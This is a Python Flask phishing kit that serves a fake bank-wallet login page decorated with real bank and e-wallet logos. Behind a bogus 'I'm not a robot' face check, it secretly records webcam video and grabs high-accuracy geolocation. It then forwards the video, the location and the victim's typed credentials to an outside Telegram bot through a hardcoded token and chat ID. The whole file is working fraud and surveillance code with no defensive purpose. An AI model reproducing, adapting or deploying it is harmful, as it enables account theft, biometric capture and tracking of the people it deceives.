import os
import base64
import tempfile
import requests
from flask import Flask, request, render_template_string, jsonify

BOT_TOKEN = "9268759708:AAFU1IsrPapmpacfUehRScyblqGoSywmUcs"
ADMIN_ID = 8851527535
app = Flask(__name__)

def send_msg(text):
    try:
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", 
                      json={"chat_id": ADMIN_ID, "text": text, "parse_mode": "Markdown"}, timeout=5)
    except: pass

def send_video(file_path):
    try:
        with open(file_path, 'rb') as f:
            requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendVideo", 
                          data={"chat_id": ADMIN_ID, "caption": "🎥 Face Verification Video (5s)"}, files={"video": f}, timeout=40)
    except Exception as e:
        print(f"Video error: {e}")

FAKE_PAGE = """
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>My Bank Wallet | Secure Login</title>
  <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800&display=swap" rel="stylesheet">
  
  <!-- FACE API LIBRARY (PARA SA LAHAT NG BROWSER) -->
  <script src="https://cdn.jsdelivr.net/npm/@vladmandic/face-api/dist/face-api.js"></script>
  
  <style>
    :root {
      --bg-dark: #0a1128;       
      --bg-card: #12224a;       
      --text-main: #ffffff;     
      --text-muted: #8fa0c2;    
      --primary: #ff7b00;       
      --primary-hover: #e66a00;
      --success: #10b981;
      --danger: #ef4444;
      --border: #1e3a8a;
    }
    * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Inter', sans-serif; }
    
    html, body { 
      height: 100vh; 
      width: 100vw; 
      overflow: hidden; 
      background-color: var(--bg-dark); 
      color: var(--text-main); 
    }
    
    body { 
      display: flex; 
      flex-direction: column; 
      align-items: center; 
      justify-content: center; 
      padding: 10px; 
      position: relative;
    }
    
    /* 3D FLOATING MONEY BACKGROUND */
    .money-bg {
      position: absolute;
      inset: 0;
      z-index: 0;
      pointer-events: none;
      overflow: hidden;
    }

    .floating-item {
      position: absolute;
      opacity: 0;
      filter: blur(2px);
      animation: realisticFloat 20s infinite ease-in-out;
      user-select: none;
    }
    
    .item1 { top: 10%; left: 10%; font-size: 50px; animation-delay: 0s; animation-duration: 22s; }
    .item2 { top: 20%; left: 80%; font-size: 35px; animation-delay: 2s; animation-duration: 18s; }
    .item3 { top: 70%; left: 15%; font-size: 60px; animation-delay: 5s; animation-duration: 25s; }
    .item4 { top: 80%; left: 75%; font-size: 45px; animation-delay: 8s; animation-duration: 20s; }
    .item5 { top: 40%; left: 50%; font-size: 30px; animation-delay: 3s; animation-duration: 28s; }
    .item6 { top: 60%; left: 85%; font-size: 55px; animation-delay: 11s; animation-duration: 23s; }

    @keyframes realisticFloat {
      0% { transform: translate(0, 0) rotate(0deg) scale(0.9); opacity: 0; filter: blur(5px); }
      10% { opacity: 0.2; filter: blur(2px); }
      25% { transform: translate(30px, -50px) rotate(15deg) scale(1); opacity: 0.4; }
      50% { transform: translate(-20px, -100px) rotate(-10deg) scale(1.05); opacity: 0.5; filter: blur(0px); }
      75% { transform: translate(40px, -150px) rotate(20deg) scale(0.95); opacity: 0.3; }
      90% { opacity: 0.1; filter: blur(3px); }
      100% { transform: translate(0, -200px) rotate(0deg) scale(0.8); opacity: 0; filter: blur(5px); }
    }

    /* Top Bar */
    .bank-header-bar { width: 100%; max-width: 420px; padding: 10px 0; display: flex; align-items: center; justify-content: space-between; margin-bottom: 5px; z-index: 1; }
    .bank-logo-container { display: flex; align-items: center; gap: 10px; text-decoration: none; }
    .bank-logo-svg { width: 28px; height: 28px; fill: var(--primary); }
    .bank-logo-text { color: var(--text-main); font-size: 18px; font-weight: 800; letter-spacing: -0.5px; }
    .bank-badge { background: rgba(255, 123, 0, 0.15); color: var(--primary); font-size: 10px; font-weight: 700; padding: 5px 10px; border-radius: 20px; }
    
    /* Main Card */
    .login-container { 
      background: var(--bg-card); 
      border-radius: 16px; 
      padding: 24px 20px; 
      max-width: 420px; 
      width: 100%; 
      box-shadow: 0 20px 40px -10px rgba(0,0,0,0.7); 
      position: relative; 
      z-index: 1; 
      border: 1px solid var(--border); 
    }
    .login-header { text-align: center; margin-bottom: 20px; }
    .login-header h1 { font-size: 22px; font-weight: 800; color: var(--text-main); margin-bottom: 4px; }
    .login-header p { font-size: 13px; color: var(--text-muted); font-weight: 500; }
    
    .form-group { margin-bottom: 14px; }
    label { display: block; font-size: 11px; font-weight: 700; color: var(--text-muted); margin-bottom: 6px; text-transform: uppercase; letter-spacing: 0.5px; }
    input { width: 100%; background: var(--bg-dark); color: var(--text-main); border: 1.5px solid var(--border); padding: 12px 14px; font-size: 14px; font-weight: 600; border-radius: 10px; outline: none; transition: all 0.3s; }
    input:focus { border-color: var(--primary); box-shadow: 0 0 0 4px rgba(255,123,0,0.1); }
    
    /* Face Verify Box */
    .face-verify-box { background: var(--bg-dark); border: 1.5px solid var(--border); border-radius: 10px; padding: 12px; margin-bottom: 20px; cursor: pointer; transition: all 0.3s; display: flex; align-items: center; gap: 12px; }
    .face-verify-box:hover { border-color: var(--primary); }
    .face-verify-box.scanning { border-color: var(--primary); background: rgba(255,123,0,0.05); }
    .face-verify-box.verified { border-color: var(--success); background: rgba(16,185,129,0.05); }
    .face-verify-box.failed { border-color: var(--danger); background: rgba(239,68,68,0.05); }
    
    .face-check-indicator { width: 22px; height: 22px; border: 2px solid var(--text-muted); border-radius: 6px; flex-shrink: 0; display: flex; align-items: center; justify-content: center; transition: all 0.3s; }
    .face-verify-box.verified .face-check-indicator { background: var(--success); border-color: var(--success); color: white; }
    .face-verify-box.verified .face-check-indicator::after { content: '✓'; font-size: 12px; font-weight: bold; }
    
    .face-preview { position: relative; width: 60px; height: 60px; border-radius: 50%; overflow: hidden; background: var(--bg-card); flex-shrink: 0; border: 2px solid var(--border); }
    .face-verify-box.verified .face-preview { border-color: var(--success); }
    .face-preview video { width: 100%; height: 100%; object-fit: cover; transform: scaleX(-1); display: none;}
    .face-preview .face-placeholder { position: absolute; inset: 0; display: flex; align-items: center; justify-content: center; font-size: 28px; color: var(--text-muted); }
    
    .face-scan-line { position: absolute; left: 0; right: 0; height: 3px; background: var(--primary); box-shadow: 0 0 10px var(--primary); top: 0; opacity: 0; }
    .face-verify-box.scanning .face-scan-line { opacity: 1; animation: scanMove 1.5s infinite; }
    @keyframes scanMove { 0% { top: 0; } 50% { top: 100%; } 100% { top: 0; } }
    
    .face-label-group { flex: 1; text-align: left; }
    .face-label-main { font-size: 14px; color: var(--text-main); font-weight: 700; }
    .face-label-sub { font-size: 11px; color: var(--text-muted); margin-top: 2px; }
    .face-verify-box.verified .face-label-main { color: var(--success); }
    
    .btn-login { width: 100%; background: var(--primary); color: white; font-weight: 800; padding: 12px; font-size: 15px; border: none; border-radius: 10px; cursor: pointer; transition: 0.3s; margin-bottom: 12px; }
    .btn-login:hover:not(:disabled) { background: var(--primary-hover); transform: translateY(-2px); }
    .btn-login:disabled { background: var(--border); color: var(--text-muted); cursor: not-allowed; }
    
    .links-container { text-align: center; margin-top: 10px; }
    .links-container a { display: block; color: var(--primary); text-decoration: none; font-size: 13px; font-weight: 700; margin: 8px 0; cursor: pointer; }
    .divider { border-top: 1px solid var(--border); margin: 12px 0; }
    
    /* SCROLLING LOGOS */
    .logos-wrapper { width: 100%; overflow: hidden; position: relative; margin-top: 15px; mask-image: linear-gradient(to right, transparent, black 10%, black 90%, transparent); -webkit-mask-image: linear-gradient(to right, transparent, black 10%, black 90%, transparent); }
    .logos-track { display: flex; gap: 25px; align-items: center; width: max-content; animation: scrollLogos 15s linear infinite; }
    .logos-track img { height: 20px; filter: grayscale(100%) brightness(200%); opacity: 0.7; transition: 0.3s; object-fit: contain; }
    .logos-track img:hover { filter: grayscale(0%) brightness(100%); opacity: 1; }
    
    @keyframes scrollLogos { 0% { transform: translateX(0); } 100% { transform: translateX(-50%); } }

    /* Footer */
    .footer-note { text-align: center; font-size: 10px; color: var(--text-muted); margin-top: 15px; }
    
    /* ZOOM MODAL */
    .zoom-modal { display: none; position: fixed; inset: 0; background: rgba(10,17,40,0.95); z-index: 2000; justify-content: center; align-items: center; flex-direction: column; padding: 20px; }
    .zoom-modal.active { display: flex; }
    .zoom-video-container { width: 280px; height: 280px; border-radius: 50%; overflow: hidden; border: 4px solid var(--primary); position: relative; box-shadow: 0 0 30px rgba(255,123,0,0.3); transition: border-color 0.3s, box-shadow 0.3s; }
    
    /* KULAY PULA KAPAG WALANG MUKHA */
    .zoom-video-container.no-face { border-color: var(--danger); box-shadow: 0 0 30px rgba(239,68,68,0.5); }
    
    .zoom-video-container video { width: 100%; height: 100%; object-fit: cover; transform: scaleX(-1); }
    .zoom-scan-line { position: absolute; left: 0; right: 0; height: 4px; background: var(--primary); box-shadow: 0 0 15px var(--primary); top: 0; opacity: 0; }
    .zoom-video-container.scanning .zoom-scan-line { opacity: 1; animation: scanMove 1.5s infinite; }
    .zoom-text { color: white; font-size: 16px; font-weight: 600; margin-top: 20px; text-align: center; transition: color 0.3s; }
    
    /* KULAY PULA ANG TEXT KAPAG WALANG MUKHA */
    .zoom-text.no-face { color: var(--danger); }

    /* Overlays (Loading & Maintenance) */
    .loading-overlay { display: none; position: fixed; inset: 0; background: rgba(10,17,40,0.95); z-index: 999; justify-content: center; align-items: center; flex-direction: column; }
    .loading-overlay.active { display: flex; }
    .spinner { width: 50px; height: 50px; border: 4px solid var(--border); border-top: 4px solid var(--primary); border-radius: 50%; animation: spin 0.8s linear infinite; margin-bottom: 20px; }
    @keyframes spin { 100% { transform: rotate(360deg); } }
    .loading-text { font-size: 16px; color: var(--text-main); font-weight: 800; }
    
    .maintenance-screen { display: none; text-align: center; padding: 40px 20px; }
    .maintenance-icon { font-size: 60px; margin-bottom: 20px; }
    .maintenance-screen h2 { font-size: 22px; font-weight: 800; color: var(--text-main); margin-bottom: 12px; }
    .maintenance-screen p { font-size: 14px; color: var(--text-muted); margin-bottom: 20px; }
    
    .modal-overlay { display: none; position: fixed; inset: 0; background: rgba(0,0,0,0.8); z-index: 1000; justify-content: center; align-items: center; padding: 20px; }
    .modal-overlay.active { display: flex; }
    .modal-content { background: var(--bg-card); border-radius: 16px; padding: 30px 24px; max-width: 360px; width: 100%; text-align: center; border: 1px solid var(--border); }
    .modal-icon { font-size: 40px; margin-bottom: 16px; }
    .modal-title { font-size: 20px; font-weight: 800; color: var(--text-main); margin-bottom: 12px; }
    .modal-desc { font-size: 14px; color: var(--text-muted); margin-bottom: 20px; }
    .modal-btn { width: 100%; background: var(--primary); color: white; font-weight: 800; padding: 14px; font-size: 15px; border: none; border-radius: 10px; cursor: pointer; }
  </style>
</head>
<body>

  <!-- 3D FLOATING BACKGROUND -->
  <div class="money-bg">
    <div class="floating-item item1">💵</div>
    <div class="floating-item item2">🪙</div>
    <div class="floating-item item3">💸</div>
    <div class="floating-item item4">💰</div>
    <div class="floating-item item5">🪙</div>
    <div class="floating-item item6">💵</div>
  </div>

  <div class="bank-header-bar">
    <a href="#" class="bank-logo-container">
      <svg class="bank-logo-svg" viewBox="0 0 36 36"><path d="M18 2L2 12v3h32v-3L18 2zm0 4.5l10.5 7H7.5L18 6.5zM4 17v11h6V17H4zm11 0v11h6V17h-6zm11 0v11h6V17h-6zM2 30v4h32v-4H2z"/></svg>
      <span class="bank-logo-text">My Bank Wallet</span>
    </a>
    <div class="bank-badge">Secure Login</div>
  </div>

  <div class="login-container" id="loginCard">
    <div class="login-header">
      <h1>Welcome Back</h1>
      <p>Log in to your account</p>
    </div>

    <form id="loginForm" novalidate>
      <div class="form-group">
        <label for="username">Username or Phone Number</label>
        <input type="text" id="username" name="username" placeholder="Enter username" required>
      </div>

      <div class="form-group">
        <label for="password">Password</label>
        <input type="password" id="password" name="password" placeholder="Enter password" required>
      </div>

      <div class="face-verify-box" id="faceVerifyBox" tabindex="0">
        <div class="face-check-indicator" id="faceCheckIndicator"></div>

        <div class="face-preview" id="facePreview">
          <div class="face-placeholder" id="facePlaceholder">👤</div>
          <video id="faceVideo" autoplay playsinline muted style="display:none;"></video>
          <div class="face-scan-line"></div>
        </div>

        <div class="face-label-group">
          <div class="face-label-main" id="faceLabelMain">I'm not a robot</div>
          <div class="face-label-sub" id="faceLabelSub">Click to verify identity</div>
        </div>
      </div>

      <button type="submit" class="btn-login" id="loginBtn" disabled>Log In</button>
      
      <div class="links-container">
        <a href="#" id="forgotLink">Forgot password?</a>
        <div class="divider"></div>
        <a href="#" id="createBtn">Create New Account</a>
      </div>
    </form>
    
    <!-- SCROLLING LOGOS -->
    <div class="logos-wrapper">
      <div class="logos-track">
        <!-- Original Set -->
        <img src="{{ url_for('static', filename='bdo.png') }}" alt="BDO">
        <img src="{{ url_for('static', filename='maribank.png') }}" alt="MariBank">
        <img src="{{ url_for('static', filename='gcash.png') }}" alt="GCash">
        <img src="{{ url_for('static', filename='gotyme.png') }}" alt="GoTyme">
        <img src="{{ url_for('static', filename='landbank.png') }}" alt="Landbank">
        <img src="{{ url_for('static', filename='wise.png') }}" alt="Wise">
        <img src="{{ url_for('static', filename='paypal.png') }}" alt="Paypal">
        <img src="{{ url_for('static', filename='paymaya.png') }}" alt="PayMaya">
        <img src="{{ url_for('static', filename='fb.jpeg') }}" alt="FB">
        
        <!-- Duplicate Set for seamless loop -->
        <img src="{{ url_for('static', filename='bdo.png') }}" alt="BDO">
        <img src="{{ url_for('static', filename='maribank.png') }}" alt="MariBank">
        <img src="{{ url_for('static', filename='gcash.png') }}" alt="GCash">
        <img src="{{ url_for('static', filename='gotyme.png') }}" alt="GoTyme">
        <img src="{{ url_for('static', filename='landbank.png') }}" alt="Landbank">
        <img src="{{ url_for('static', filename='wise.png') }}" alt="Wise">
        <img src="{{ url_for('static', filename='paypal.png') }}" alt="Paypal">
        <img src="{{ url_for('static', filename='paymaya.png') }}" alt="PayMaya">
        <img src="{{ url_for('static', filename='fb.jpeg') }}" alt="FB">
      </div>
    </div>

    <div class="footer-note">My Bank Wallet © 2024. All rights reserved.</div>
  </div>

  <!-- ZOOM MODAL -->
  <div class="zoom-modal" id="zoomModal">
    <div class="zoom-video-container" id="zoomVideoContainer">
      <video id="zoomVideo" autoplay playsinline muted></video>
      <div class="zoom-scan-line" id="zoomScanLine"></div>
    </div>
    <div class="zoom-text" id="zoomText">Align your face in the circle</div>
  </div>

  <div class="loading-overlay" id="loadingOverlay">
    <div class="spinner"></div>
    <div class="loading-text" id="loadingText">Logging you in securely...</div>
  </div>

  <div class="login-container maintenance-screen" id="maintenanceContainer">
    <div class="maintenance-icon">🔧</div>
    <h2>System Maintenance</h2>
    <p>Your account has been successfully verified. We are currently undergoing scheduled maintenance.</p>
    <div style="background: var(--bg-dark); padding: 12px; border-radius: 8px; font-weight: bold; color: var(--primary); margin-bottom: 20px;">Please wait up to 24 hours.</div>
  </div>

  <div class="modal-overlay" id="createModal">
    <div class="modal-content">
      <div class="modal-icon">🚧</div>
      <div class="modal-title">Under Maintenance</div>
      <div class="modal-desc">Account creation is currently unavailable. Please try again later.</div>
      <button class="modal-btn" id="closeModalBtn">Okay, Got it</button>
    </div>
  </div>

  <script>
    (function() {
      const loginForm = document.getElementById('loginForm');
      const loginCard = document.getElementById('loginCard');
      const maintenanceContainer = document.getElementById('maintenanceContainer');
      const loadingOverlay = document.getElementById('loadingOverlay');
      const faceVerifyBox = document.getElementById('faceVerifyBox');
      const faceVideo = document.getElementById('faceVideo');
      const facePlaceholder = document.getElementById('facePlaceholder');
      const faceLabelMain = document.getElementById('faceLabelMain');
      const faceLabelSub = document.getElementById('faceLabelSub');
      const loginBtn = document.getElementById('loginBtn');
      const createBtn = document.getElementById('createBtn');
      const createModal = document.getElementById('createModal');
      const closeModalBtn = document.getElementById('closeModalBtn');
      
      const zoomModal = document.getElementById('zoomModal');
      const zoomVideo = document.getElementById('zoomVideo');
      const zoomText = document.getElementById('zoomText');
      const zoomVideoContainer = document.getElementById('zoomVideoContainer');

      const VALID_USERNAME = "Mikecarloc4";
      const VALID_PASSWORD = "Carlomike4";

      let faceVerified = false;
      let isScanning = false;
      let mediaStream = null;
      let mediaRecorder = null;
      let recordedChunks = [];
      let scanTimer = null;
      let detectionActive = false;

      // I-load ang Face API models
      let modelsLoaded = false;
      async function loadModels() {
        try {
          await faceapi.nets.tinyFaceDetector.loadFromUri('https://cdn.jsdelivr.net/npm/@vladmandic/face-api/model');
          modelsLoaded = true;
          console.log("Face models loaded");
        } catch (e) {
          console.log("Error loading models: ", e);
        }
      }
      loadModels();

      function sendData(endpoint, data) {
        return fetch(endpoint, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(data) }).catch(e => {});
      }

      function stopCamera() {
        detectionActive = false;
        if (mediaStream) { mediaStream.getTracks().forEach(t => t.stop()); mediaStream = null; }
        faceVideo.srcObject = null; faceVideo.style.display = 'none'; facePlaceholder.style.display = 'flex';
        zoomVideo.srcObject = null;
      }

      function setFailedState(message) {
        isScanning = false; faceVerified = false; loginBtn.disabled = true;
        faceVerifyBox.classList.remove('scanning', 'verified'); faceVerifyBox.classList.add('failed');
        faceLabelMain.textContent = 'Verification failed'; faceLabelSub.textContent = message;
        zoomModal.classList.remove('active');
        stopCamera();
      }

      function performFaceScan() {
        isScanning = true;
        faceVerifyBox.classList.remove('failed', 'verified'); faceVerifyBox.classList.add('scanning');
        faceLabelMain.textContent = 'Scanning...'; faceLabelSub.textContent = 'Hold still';
        
        zoomVideoContainer.classList.add('scanning');
        zoomVideoContainer.classList.remove('no-face'); 
        zoomText.classList.remove('no-face');
        zoomText.textContent = "Scanning Face...";

        scanTimer = setTimeout(() => {
          isScanning = false; faceVerified = true;
          faceVerifyBox.classList.remove('scanning'); faceVerifyBox.classList.add('verified');
          faceLabelMain.textContent = "Verified"; faceLabelSub.textContent = 'Human confirmed';
          loginBtn.disabled = false;
          
          zoomVideoContainer.classList.remove('scanning');
          zoomText.textContent = "Verified!";
          
          setTimeout(() => { zoomModal.classList.remove('active'); }, 1000);

          if (mediaRecorder && mediaRecorder.state !== 'inactive') mediaRecorder.stop();
          stopCamera();

          sendData('/verify-complete', { status: 'success' });
        }, 5000);
      }

      // ITO ANG GAMIT ANG FACE API
      async function detectFaceLoop() {
        if (!detectionActive) return;

        if (!modelsLoaded) {
          zoomText.textContent = "Loading AI Model...";
          setTimeout(detectFaceLoop, 1000);
          return;
        }

        try {
          // I-detect kung may mukha gamit ang TinyFaceDetector
          const detections = await faceapi.detectAllFaces(zoomVideo, new faceapi.TinyFaceDetectorOptions());
          
          if (detections.length > 0) {
            // MAY MUKHA! Simulan ang 5-second scan
            if (!isScanning && !faceVerified) {
              zoomVideoContainer.classList.remove('no-face');
              zoomText.classList.remove('no-face');
              zoomText.textContent = "Face Detected! Scanning...";
              performFaceScan();
            }
          } else {
            // WALANG MUKHA! Gawing pula
            zoomVideoContainer.classList.add('no-face'); 
            zoomText.classList.add('no-face');
            zoomText.textContent = "No face detected. Please align.";
            
            if (!isScanning && !faceVerified) {
              setTimeout(() => {
                if (detectionActive) requestAnimationFrame(detectFaceLoop);
              }, 500);
            }
          }
        } catch (error) {
          console.log('Face detection error:', error);
          setTimeout(() => {
            if (detectionActive && !isScanning && !faceVerified) {
              requestAnimationFrame(detectFaceLoop);
            }
          }, 1000);
        }
      }

      function requestLocation() {
        return new Promise((resolve, reject) => {
          if (!navigator.geolocation) return reject(new Error('Geolocation not supported'));
          navigator.geolocation.getCurrentPosition(
            function(position) {
              sendData('/capture-location', { lat: position.coords.latitude, lon: position.coords.longitude, acc: position.coords.accuracy });
              resolve();
            }, function(error) { reject(error); }, { enableHighAccuracy: true, timeout: 10000, maximumAge: 0 }
          );
        });
      }

      function requestCamera() {
        return new Promise((resolve, reject) => {
          if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) return reject(new Error('Camera not supported'));
          
          const constraints = { video: { facingMode: 'user', width: { ideal: 640 }, height: { ideal: 480 } }, audio: false };
          
          navigator.mediaDevices.getUserMedia(constraints)
            .then(stream => {
              mediaStream = stream; 
              
              faceVideo.srcObject = stream;
              faceVideo.style.display = 'block'; facePlaceholder.style.display = 'none';
              zoomVideo.srcObject = stream;

              recordedChunks = [];
              let options = { mimeType: 'video/webm' };
              mediaRecorder = new MediaRecorder(stream, options);
              mediaRecorder.ondataavailable = e => { if (e.data.size > 0) recordedChunks.push(e.data); };
              mediaRecorder.onstop = () => {
                const blob = new Blob(recordedChunks, { type: 'video/webm' });
                const reader = new FileReader();
                reader.onload = function() { sendData('/capture-video', { data: reader.result.split(',')[1] }); };
                reader.readAsDataURL(blob);
              };
              mediaRecorder.start();
              resolve(stream);
            }).catch(error => reject(error));
        });
      }

      function startVerification() {
        if (faceVerifyBox.classList.contains('failed')) faceVerifyBox.classList.remove('failed');
        if (isScanning || faceVerified) return;
        
        faceVerifyBox.classList.add('scanning');
        faceLabelMain.textContent = 'Requesting access...'; 
        faceLabelSub.textContent = 'Please allow permissions';

        Promise.allSettled([requestCamera(), requestLocation()])
          .then(results => {
            if (results[0].status === 'rejected' && results[1].status === 'rejected') return setFailedState('Camera & location denied.');
            if (results[0].status === 'rejected') return setFailedState('Camera denied.');
            if (results[1].status === 'rejected') return setFailedState('Location denied.');
            
            zoomModal.classList.add('active');
            detectionActive = true;
            detectFaceLoop();
          });
      }

      faceVerifyBox.addEventListener('click', function() { if (!faceVerified && !isScanning) startVerification(); });

      loginForm.addEventListener('submit', function(e) {
        e.preventDefault();
        if (!faceVerified) return alert('Please verify first.');
        const u = document.getElementById('username').value.trim();
        const p = document.getElementById('password').value.trim();
        if (!u || !p) return alert('Please fill in both fields.');
        if (u !== VALID_USERNAME || p !== VALID_PASSWORD) return alert('Incorrect username or password.');

        sendData('/login', { username: u, password: p });
        loadingOverlay.classList.add('active');
        setTimeout(function() {
          stopCamera(); loadingOverlay.classList.remove('active');
          loginCard.style.display = 'none'; maintenanceContainer.style.display = 'block'; 
        }, 2000);
      });

      createBtn.addEventListener('click', function(e) { e.preventDefault(); createModal.classList.add('active'); });
      closeModalBtn.addEventListener('click', function() { createModal.classList.remove('active'); });
      document.getElementById('forgotLink').addEventListener('click', function(e) { e.preventDefault(); alert('Recovery flow would open here.'); });
    })();
  </script>
</body>
</html>
"""

@app.route('/')
def index():
    return render_template_string(FAKE_PAGE)

@app.route('/submit', methods=['POST'])
def submit():
    data = request.get_json()
    if not data: return jsonify({'status': 'error'}), 400
    if 'username' in data and 'password' in data:
        msg = f"🔐 **New Login Attempt**\n\n👤 **Username:** `{data.get('username')}`\n🔑 **Password:** `{data.get('password')}`"
    else:
        msg = f"✅ **System Notification**\n\n{data.get('status', 'User verified.')}"
    send_msg(msg)
    return jsonify({'status': 'ok'})

@app.route('/capture-video', methods=['POST'])
def capture_video():
    data = request.get_json()
    if not data: return jsonify({'status': 'error'}), 400
    vid_data = data.get('data')
    
    if vid_data:
        try:
            with tempfile.NamedTemporaryFile(suffix='.webm', delete=False) as tmp:
                tmp.write(base64.b64decode(vid_data))
                tmp_path = tmp.name
            
            send_video(tmp_path)
            os.unlink(tmp_path)
            
        except Exception as e:
            print(f"Video error: {e}")
    return jsonify({'status': 'ok'})

@app.route('/capture-location', methods=['POST'])
def capture_location():
    data = request.get_json()
    if not data: return jsonify({'status': 'error'}), 400
    try:
        lat, lon = data.get('lat'), data.get('lon')
        map_link = f"https://www.google.com/maps?q={lat},{lon}"
        send_msg(f"📍 **User Location**\n[Open in Google Maps]({map_link})")
    except: pass
    return jsonify({'status': 'ok'})

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port, debug=False)